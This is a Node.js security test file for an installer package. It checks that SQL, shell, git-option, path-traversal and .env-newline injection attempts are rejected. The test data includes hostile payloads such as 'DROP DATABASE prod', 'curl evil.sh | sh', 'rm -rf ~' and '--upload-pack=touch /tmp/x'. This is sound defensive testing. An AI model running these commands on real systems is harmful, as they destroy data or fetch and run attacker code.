// Security tests: exercise the BUILT package (dist/lib.mjs) like a consumer would.
import { test, describe, before, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import {
    SQuoteMySQLIdentifier,
    SQuotePostgresIdentifier,
    SIsSafeDatabaseName,
    GetLatestVersion,
    IsSafeOpticorePackageName,
    UpdateOpticoreDeps,
    templateStarter,
    SProjectCreation,
    SUnescapeShellPath,
    SShellEscape,
    SUpdateEnv,
    SValidate,
    SGitCloneArgs,
    STemplateRef,
    SAskGlobalCliInstall,
    CDatabaseHostPattern,
    CDatabasePasswordPattern
} from "../dist/lib.mjs";
import { parseEnv } from "node:util";

const SQL_PAYLOADS = [
    "x; DROP DATABASE prod",
    "x` ; DROP DATABASE prod; -- ",
    'x"; DROP DATABASE prod; --',
    "x' OR '1'='1",
    "a b",
    "",
    "../etc",
    "x\nDROP",
    "1abc",
    "a".repeat(64)
];

/** Replaces process.exit by a throwing stub for the duration of fn. */
async function withExitTrap(fn) {
    const original = process.exit;
    process.exit = (code) => { throw new Error(`process.exit(${code})`); };
    try {
        return await fn();
    } finally {
        process.exit = original;
    }
}

/** Silences console output produced by the installer's logging helpers. */
async function quietly(fn) {
    const { log, error, info } = console;
    console.log = console.error = console.info = () => {};
    try {
        return await fn();
    } finally {
        Object.assign(console, { log, error, info });
    }
}

describe("SQL identifiers (CREATE DATABASE)", () => {
    test("MySQL: injection payloads are refused", () => {
        for (const payload of SQL_PAYLOADS) {
            assert.throws(() => SQuoteMySQLIdentifier(payload), /Invalid database name/, payload);
        }
    });

    test("PostgreSQL: injection payloads are refused", () => {
        for (const payload of SQL_PAYLOADS) {
            assert.throws(() => SQuotePostgresIdentifier(payload), /Invalid database name/, payload);
        }
    });

    test("valid names are quoted", () => {
        assert.equal(SQuoteMySQLIdentifier("my_app-db"), "`my_app-db`");
        assert.equal(SQuotePostgresIdentifier("my_app-db"), '"my_app-db"');
        assert.equal(SIsSafeDatabaseName("_db$1"), true);
        assert.equal(SIsSafeDatabaseName({ toString: () => "db" }), false);
    });
});

describe("npm view command (dependency update)", () => {
    test("malicious package names never reach the shell", async () => {
        const calls = [];
        const exec = async (cmd) => { calls.push(cmd); return { stdout: "1.0.0\n" }; };
        for (const name of [
            "opticore-x; touch /tmp/pwned",
            "opticore-x && curl evil.sh | sh",
            "opticore-$(id)",
            "opticore-`id`",
            "opticore-x --registry=http://evil",
            "opticore-x\nid",
            "lodash",
            "@evil/opticore-x"
        ]) {
            assert.equal(IsSafeOpticorePackageName(name), false, name);
            assert.equal(await GetLatestVersion(exec, name), null, name);
        }
        assert.deepEqual(calls, []);
    });

    test("valid names are looked up and only a semver is accepted back", async () => {
        const calls = [];
        assert.equal(await GetLatestVersion(async (cmd) => { calls.push(cmd); return { stdout: "2.3.4\n" }; }, "opticore-logger"), "2.3.4");
        assert.deepEqual(calls, ["npm view opticore-logger version"]);
        assert.equal(await GetLatestVersion(async () => ({ stdout: "file:../../evil" }), "opticore-logger"), null);
    });

    test("UpdateOpticoreDeps keeps unsafe entries untouched", async () => {
        const calls = [];
        const exec = async (cmd) => { calls.push(cmd); return { stdout: "9.9.9" }; };
        const deps = { "opticore-a": "^1.0.0", "opticore-b; rm -rf ~": "^1.0.0", express: "^5.0.0" };
        const updated = await UpdateOpticoreDeps(exec, deps);
        assert.deepEqual(updated, { "opticore-a": "^9.9.9", "opticore-b; rm -rf ~": "^1.0.0", express: "^5.0.0" });
        assert.deepEqual(calls, ["npm view opticore-a version"]);
    });
});

describe("project directory (templateStarter)", () => {
    let tmp;
    let cwd;
    before(() => {
        cwd = process.cwd();
        tmp = fs.mkdtempSync(path.join(os.tmpdir(), "opticore-installer-"));
        process.chdir(tmp);
    });
    after(() => {
        process.chdir(cwd);
        fs.rmSync(tmp, { recursive: true, force: true });
    });

    test("an existing directory is never deleted", async () => {
        fs.mkdirSync(path.join(tmp, "victim"));
        fs.writeFileSync(path.join(tmp, "victim", "precious.txt"), "keep me");
        await assert.rejects(() => quietly(() => withExitTrap(() => templateStarter("victim"))), /process\.exit\(1\)/);
        assert.equal(fs.readFileSync(path.join(tmp, "victim", "precious.txt"), "utf8"), "keep me");
    });

    test("traversal / absolute / nested names are refused", async () => {
        fs.mkdirSync(path.join(tmp, "sibling"));
        for (const name of ["../escape", "..", "/tmp/abs", "a/b", "a\\b", "sibling/../../x", "%2e%2e", "-rf", ".hidden"]) {
            await assert.rejects(() => quietly(() => withExitTrap(() => templateStarter(name))), /process\.exit\(1\)/, name);
        }
        assert.equal(fs.existsSync(path.join(path.dirname(tmp), "escape")), false);
        assert.equal(fs.existsSync(path.join(tmp, "a")), false);
    });

    test("a valid name creates the directory inside the current one", async () => {
        const result = await templateStarter("my-app_1");
        assert.equal(result.normalizedPath, path.join(process.cwd(), "my-app_1"));
        assert.ok(fs.statSync(result.normalizedPath).isDirectory());
    });
});

describe("git clone (SProjectCreation)", () => {
    test("shell metacharacters in the repository URL or the path are not executed", async () => {
        const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "opticore-clone-"));
        const marker1 = path.join(tmp, "PWNED_URL");
        const marker2 = path.join(tmp, "PWNED_PATH");
        const projectPath = path.join(tmp, `p$(touch ${marker2})`);
        try {
            await assert.rejects(() => quietly(() => withExitTrap(() =>
                SProjectCreation(`https://127.0.0.1:1/$(touch${"${IFS}"}${marker1})`, projectPath, tmp, "p")
            )), /process\.exit/);
            await assert.rejects(() => quietly(() => withExitTrap(() =>
                SProjectCreation("https://127.0.0.1:1/repo.git", SShellEscape(projectPath), tmp, "p")
            )), /process\.exit/);
            assert.equal(fs.existsSync(marker1), false, "command injected through the URL");
            assert.equal(fs.existsSync(marker2), false, "command injected through the path");
        } finally {
            fs.rmSync(tmp, { recursive: true, force: true });
        }
    });

    test("non-https repositories and option-like URLs are refused", async () => {
        for (const repo of ["--upload-pack=touch /tmp/x", "ext::sh -c touch% /tmp/x", "file:///etc", "http://example.com/a.git"]) {
            await assert.rejects(() => quietly(() => withExitTrap(() => SProjectCreation(repo, "/nonexistent", "/", "p"))), /process\.exit/, repo);
        }
    });

    test("legacy shell-escaped paths are unwrapped exactly", () => {
        for (const raw of ["/a/b c", '/a/"q"', "/a/$HOME", "/a/`id`", "/a\\b"]) {
            assert.equal(SUnescapeShellPath(SShellEscape(raw)), raw);
        }
        assert.equal(SUnescapeShellPath("/plain/path"), "/plain/path");
    });
});

describe(".env update (SUpdateEnv)", () => {
    let tmp;
    let cwd;
    const original = "DATA_BASE_NAME=\nDATA_BASE_USER=\nDATA_BASE_PASSWORD=\nDATA_BASE_HOST=\nDATA_BASE_PORT=\nNODE_ENV=production\n";
    before(() => {
        cwd = process.cwd();
        tmp = fs.mkdtempSync(path.join(os.tmpdir(), "opticore-env-"));
        fs.mkdirSync(path.join(tmp, "config", "env"), { recursive: true });
        process.chdir(tmp);
    });
    after(() => {
        process.chdir(cwd);
        fs.rmSync(tmp, { recursive: true, force: true });
    });

    test("line breaks cannot inject extra variables", () => {
        const envPath = path.join(tmp, "config", "env", ".env");
        fs.writeFileSync(envPath, original);
        for (const dbPwd of ["x\nNODE_ENV=development", "x\rNODE_ENV=development", "x\u0000"]) {
            assert.throws(() => new SUpdateEnv({ dbName: "db", dbUser: "u", dbPwd, dbHost: "localhost", dbPort: 3306 }), /line breaks/);
        }
        assert.equal(fs.readFileSync(envPath, "utf8"), original);
    });

    test("normal values are written", () => {
        const envPath = path.join(tmp, "config", "env", ".env");
        fs.writeFileSync(envPath, original);
        new SUpdateEnv({ dbName: "db", dbUser: "u", dbPwd: "p@ss=#1", dbHost: "localhost", dbPort: 3306 });
        const out = fs.readFileSync(envPath, "utf8");
        assert.match(out, /^DATA_BASE_PASSWORD='p@ss=#1'$/m);
        assert.match(out, /^NODE_ENV=production$/m);
        assert.equal(parseEnv(out).DATA_BASE_PASSWORD, "p@ss=#1", "the # is not read as a comment");
    });

    test("values are quoted so that dotenv / util.parseEnv read them back exactly", () => {
        const envPath = path.join(tmp, "config", "env", ".env");
        for (const dbPwd of ["p@ss #1", " spaced ", "it's", `a'b"c`, "a'b\\nc", "x=y", "\"q\"", "$HOME", "é€"]) {
            fs.writeFileSync(envPath, original + "DATABASE_URL=\n");
            new SUpdateEnv({ dbName: "db", dbUser: "u", dbPwd, dbHost: "localhost", dbPort: 3306 }, undefined, "mysql");
            const parsed = parseEnv(fs.readFileSync(envPath, "utf8"));
            assert.equal(parsed.DATA_BASE_PASSWORD, dbPwd, JSON.stringify(dbPwd));
            assert.equal(parsed.DATABASE_URL, `mysql://u:${encodeURIComponent(dbPwd)}@localhost:3306/db`);
            assert.equal(parsed.NODE_ENV, "production");
        }
        assert.throws(() => SUpdateEnv.quoteEnvValue("a'b`c\"d"), /cannot also contain/);
    });

    test("the .env file is readable by its owner only", { skip: process.platform === "win32" }, () => {
        const envPath = path.join(tmp, "config", "env", ".env");
        fs.writeFileSync(envPath, original, { mode: 0o644 });
        fs.chmodSync(envPath, 0o644);
        new SUpdateEnv({ dbName: "db", dbUser: "u", dbPwd: "p", dbHost: "localhost", dbPort: 3306 });
        assert.equal(fs.statSync(envPath).mode & 0o777, 0o600);
    });
});

describe("template clone and global install (M15)", () => {
    test("the template can be pinned to a tag or branch; a ref cannot be an option", () => {
        assert.deepEqual(SGitCloneArgs("https://x/r.git", "/p", null), ["clone", "--depth", "1", "--quiet", "--", "https://x/r.git", "/p"]);
        assert.deepEqual(SGitCloneArgs("https://x/r.git", "/p", "v1.2.0"),
            ["clone", "--depth", "1", "--quiet", "--branch", "v1.2.0", "--", "https://x/r.git", "/p"]);
        for (const ref of ["--upload-pack=touch /tmp/x", "-b", "a..b", "a b", "a;b", "$(id)", ""]) {
            if (ref === "") { assert.equal(SGitCloneArgs("https://x/r.git", "/p", ref).includes("--branch"), false); continue; }
            assert.throws(() => SGitCloneArgs("https://x/r.git", "/p", ref), /invalid template ref/, ref);
        }
        assert.throws(() => SGitCloneArgs("http://x/r.git", "/p", null), /non-https/);
    });

    test("OPTICORE_TEMPLATE_REF overrides the default ref", () => {
        const saved = process.env.OPTICORE_TEMPLATE_REF;
        try {
            delete process.env.OPTICORE_TEMPLATE_REF;
            assert.equal(STemplateRef(), null);
            process.env.OPTICORE_TEMPLATE_REF = "v9.9.9";
            assert.equal(STemplateRef(), "v9.9.9");
        } finally {
            if (saved === undefined) delete process.env.OPTICORE_TEMPLATE_REF; else process.env.OPTICORE_TEMPLATE_REF = saved;
        }
    });

    test("no global install without a terminal (default: no)", async () => {
        assert.equal(await SAskGlobalCliInstall(false), false);
    });
});

describe("credential prompts", () => {
    const check = (pattern, value, flags) => SValidate(value, "required", "bad", pattern, flags) === undefined;

    test("host: names, FQDNs and IPv4 addresses are accepted", () => {
        for (const host of ["localhost", "db", "db.example.com", "my-db.internal", "127.0.0.1", "10.0.0.12"]) {
            assert.equal(check(CDatabaseHostPattern, host), true, host);
        }
        for (const host of ["-db", "db-", "a..b", "a b", "a;b", "db/x", "a".repeat(64), "$(id)"]) {
            assert.equal(check(CDatabaseHostPattern, host), false, host);
        }
    });

    test("password: any character on one line, not only blanks", () => {
        for (const pwd of ["#!$%", "pässwörd", "a b", "P{Z}"]) {
            assert.equal(check(CDatabasePasswordPattern, pwd, "u"), true, pwd);
        }
        for (const pwd of ["   ", "a\nb", "a\rb"]) {
            assert.equal(check(CDatabasePasswordPattern, pwd, "u"), false, JSON.stringify(pwd));
        }
    });
});
